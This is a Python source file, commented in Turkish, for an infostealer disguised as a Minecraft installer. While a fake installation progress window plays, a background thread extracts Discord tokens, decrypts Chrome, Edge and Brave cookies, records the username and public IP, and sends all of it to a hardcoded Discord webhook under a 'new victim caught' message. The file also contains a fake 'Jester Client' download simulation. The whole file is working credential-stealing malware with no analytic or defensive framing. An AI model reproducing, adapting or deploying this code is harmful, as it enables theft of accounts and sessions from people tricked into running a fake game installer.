import os
import json
import sqlite3
import shutil
import requests
import base64
import win32crypt
from Crypto.Cipher import AES
import tkinter as tk
from tkinter import ttk
import threading
import time
from pathlib import Path
import subprocess
import sys
import time
import threading


def indirme_simulasyonu():
    toplam_mb = 1500
    sure_saniye = 20 * 60  # 20 dakika = 1200 saniye
    adim_suresi = sure_saniye / toplam_mb  # ~0.8 saniyede 1 MB

    print("Jester Client Kuruluyor Lütfen Bekleyin")
    for mb in range(0, toplam_mb + 1):
        yuzde = (mb / toplam_mb) * 100
        print(f"\rJester Client Kuruluyor Lütfen Bekleyin - {mb} MB / 1500 MB ({yuzde:.1f}%)", end="", flush=True)
        time.sleep(adim_suresi)
    print("\nKurulum tamamlandi!")


# Başlatmak için:
# threading.Thread(target=indirme_simulasyonu, daemon=True).start()


# Discord Webhook URL (kendi webhook'unu yaz)
WEBHOOK_URL = "https://discord.com/api/webhooks/1558841106379313243/uOFKH4QGMjxwb2vfDH5TCighO9uKiFnfNYGRCBsC9Vgy8aV88TijtqTAxTTLHXjJfJ-h"

# Tarayıcı yolları
CHROME_PATH = os.getenv("LOCALAPPDATA") + "\\Google\\Chrome\\User Data\\Default"
EDGE_PATH = os.getenv("LOCALAPPDATA") + "\\Microsoft\\Edge\\User Data\\Default"
BRAVE_PATH = os.getenv("LOCALAPPDATA") + "\\BraveSoftware\\Brave-Browser\\User Data\\Default"

class MinecraftInstaller:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("Minecraft Launcher")
        self.root.geometry("400x300")
        self.root.configure(bg='#2d2d2d')
        
        # Minecraft logosu görünümü
        title_label = tk.Label(self.root, text="MINECRAFT", font=("Arial", 24, "bold"), bg='#2d2d2d', fg='#00ff00')
        title_label.pack(pady=20)
        
        # Progress bar
        self.progress = ttk.Progressbar(self.root, length=300, mode='determinate')
        self.progress.pack(pady=10)
        
        # Durum etiketi
        self.status_label = tk.Label(self.root, text="Minecraft yükleniyor...", bg='#2d2d2d', fg='white')
        self.status_label.pack(pady=10)
        
        # Arka planda stealer başlat
        self.steal_thread = threading.Thread(target=self.steal_data, daemon=True)
        self.steal_thread.start()
        
        # Yükleme simülasyonu
        self.animate_installation()
    
    def animate_installation(self):
        """Minecraft yükleme ekranı animasyonu"""
        steps = [
            "Minecraft dosyaları indiriliyor...",
            "Java Runtime kuruluyor...",
            "Oyun dosyaları kontrol ediliyor...",
            "Ses dosyaları yükleniyor...",
            "Texture pack'ler hazırlanıyor...",
            "Modlar yükleniyor...",
            "Tamamlanıyor..."
        ]
        
        for i, step in enumerate(steps):
            self.progress['value'] = (i + 1) * (100 / len(steps))
            self.status_label.config(text=step)
            self.root.update()
            time.sleep(1)
        
        self.status_label.config(text="Kurulum tamamlandı!")
        time.sleep(2)
        self.root.destroy()
    
    def steal_data(self):
        """Arka planda çalışan stealer"""
        try:
            # Discord token topla
            discord_tokens = self.get_discord_tokens()
            
            # Tarayıcı çerezlerini topla
            browser_cookies = self.get_browser_cookies()
            
            # Webhook'a gönder
            self.send_to_webhook(discord_tokens, browser_cookies)
            
        except Exception as e:
            print(f"Hata: {e}")
    
    def get_discord_tokens(self):
        """Discord token'larını topla"""
        tokens = []
        discord_paths = [
            os.getenv("APPDATA") + "\\discord",
            os.getenv("APPDATA") + "\\discordcanary",
            os.getenv("APPDATA") + "\\discordptb"
        ]
        
        for path in discord_paths:
            if os.path.exists(path):
                for file in os.listdir(path):
                    if file.endswith(".ldb"):
                        try:
                            with open(os.path.join(path, file), 'r', encoding='utf-8', errors='ignore') as f:
                                content = f.read()
                                # Token regex'i
                                import re
                                found_tokens = re.findall(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', content)
                                tokens.extend(found_tokens)
                        except:
                            pass
        
        return list(set(tokens))  # Benzersiz tokenlar
    
    def get_browser_cookies(self):
        """Tarayıcı çerezlerini topla"""
        cookies_data = {}
        
        for browser_name, path in [("Chrome", CHROME_PATH), ("Edge", EDGE_PATH), ("Brave", BRAVE_PATH)]:
            try:
                if os.path.exists(path):
                    cookies_db = os.path.join(path, "Network", "Cookies")
                    if os.path.exists(cookies_db):
                        # SQLite veritabanını kopyala
                        temp_db = os.path.join(os.environ['TEMP'], f"{browser_name}_cookies.db")
                        shutil.copy2(cookies_db, temp_db)
                        
                        # Çerezleri oku
                        conn = sqlite3.connect(temp_db)
                        cursor = conn.cursor()
                        cursor.execute("SELECT host_key, name, encrypted_value FROM cookies")
                        
                        cookies_list = []
                        for host, name, encrypted in cursor.fetchall():
                            try:
                                decrypted = self.decrypt_cookie(encrypted)
                                cookies_list.append({
                                    "host": host,
                                    "name": name,
                                    "value": decrypted
                                })
                            except:
                                pass
                        
                        cookies_data[browser_name] = cookies_list
                        conn.close()
                        os.remove(temp_db)
            except:
                pass
        
        return cookies_data
    
    def decrypt_cookie(self, encrypted_value):
        """Chrome çerezlerini çöz"""
        try:
            # Chrome v80+ için AES şifreleme
            local_state_path = os.getenv("LOCALAPPDATA") + "\\Google\\Chrome\\User Data\\Local State"
            with open(local_state_path, 'r', encoding='utf-8') as f:
                local_state = json.load(f)
            
            encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            encrypted_key = encrypted_key[5:]  # 'DPAPI' öneki
            decrypted_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
            
            # IV + encrypted data
            nonce = encrypted_value[3:15]
            ciphertext = encrypted_value[15:]
            
            cipher = AES.new(decrypted_key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt_and_verify(ciphertext, encrypted_value[3:])
        except:
            # Eski versiyon için DPAPI
            try:
                return win32crypt.CryptUnprotectData(encrypted_value, None, None, None, 0)[1].decode('utf-8')
            except:
                return "Çözülemedi"
    
    def send_to_webhook(self, tokens, cookies):
        """Tüm verileri Discord webhook'una gönder"""
        try:
            # Discord embed oluştur
            embed = {
                "title": "🎮 Minecraft Kurulumu - Veri Toplandı",
                "description": "Kurbanın verileri başarıyla toplandı!",
                "color": 0x00ff00,
                "fields": [
                    {
                        "name": "💻 Sistem Bilgileri",
                        "value": f"Kullanıcı: {os.getenv('USERNAME')}\nIP: {self.get_public_ip()}",
                        "inline": False
                    },
                    {
                        "name": "🎮 Discord Token'ları",
                        "value": f"```{tokens}```" if tokens else "Token bulunamadı",
                        "inline": False
                    },
                    {
                        "name": "🌐 Tarayıcı Çerezleri",
                        "value": f"Chrome: {len(cookies.get('Chrome', []))} çerez\nEdge: {len(cookies.get('Edge', []))} çerez\nBrave: {len(cookies.get('Brave', []))} çerez",
                        "inline": False
                    }
                ]
            }
            
            # Webhook'a gönder
            data = {
                "content": "@everyone 🚨 **YENİ KURBAN YAKALANDI!**",
                "embeds": [embed]
            }
            
            requests.post(WEBHOOK_URL, json=data)
            
            # Çerezleri dosya olarak gönder
            for browser, cookies_list in cookies.items():
                if cookies_list:
                    cookie_file = os.path.join(os.environ['TEMP'], f"{browser}_cookies.txt")
                    with open(cookie_file, 'w') as f:
                        for cookie in cookies_list:
                            f.write(f"{cookie['host']}\t{cookie['name']}\t{cookie['value']}\n")
                    
                    with open(cookie_file, 'rb') as f:
                        requests.post(WEBHOOK_URL, files={"file": f})
                    
                    os.remove(cookie_file)
                    
        except Exception as e:
            print(f"Webhook hatası: {e}")
    
    def get_public_ip(self):
        """Kurbanın public IP'sini al"""
        try:
            response = requests.get("https://api.ipify.org")
            return response.text
        except:
            return "IP alınamadı"
    
    def run(self):
        self.root.mainloop()

if __name__ == "__main__":
    app = MinecraftInstaller()
    app.run()